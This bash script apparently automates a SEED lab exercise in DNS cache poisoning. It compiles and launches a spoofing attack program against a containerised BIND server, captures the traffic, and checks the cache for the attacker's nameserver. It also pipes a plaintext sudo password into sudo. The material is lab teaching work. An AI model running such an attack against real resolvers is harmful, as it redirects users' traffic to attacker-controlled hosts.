#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
cd /home/seed/lab13/remote/volumes || exit 1
c seed-attacker pkill -f attack 2>/dev/null
sed -i 's/#define SPOOF_PER_REQUEST  [0-9]*/#define SPOOF_PER_REQUEST  60/' attack.c
gcc -O2 -o attack attack.c || exit 1
c local-dns-server-10.9.0.53 rndc flush
c user-10.9.0.5 dig example.com NS +short > /dev/null
c local-dns-server-10.9.0.53 pkill tcpdump 2>/dev/null
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -s0 -w /tmp/l3.pcap 'udp and dst port 33333'
sleep 1
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker timeout 60 ./attack
sleep 4
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
echo "--- ?+????"
c local-dns-server-10.9.0.53 tcpdump -r /tmp/l3.pcap -nn 2>&1 | awk '{print $3}' | sort | uniq -c | sort -rn | head -8
for i in $(seq 1 6); do
  sleep 9
  c local-dns-server-10.9.0.53 rndc dumpdb -cache > /dev/null 2>&1
  n=$(c local-dns-server-10.9.0.53 grep -c "ns.attacker32.com" /var/cache/bind/dump.db)
  echo "t=${i} hits=$n"
  [ "$n" != "0" ] && break
done
c seed-attacker pkill -f attack 2>/dev/null
echo "--- ??"
c user-10.9.0.5 dig www.example.com +short
c user-10.9.0.5 dig abcde.example.com +short
echo "=== DONE"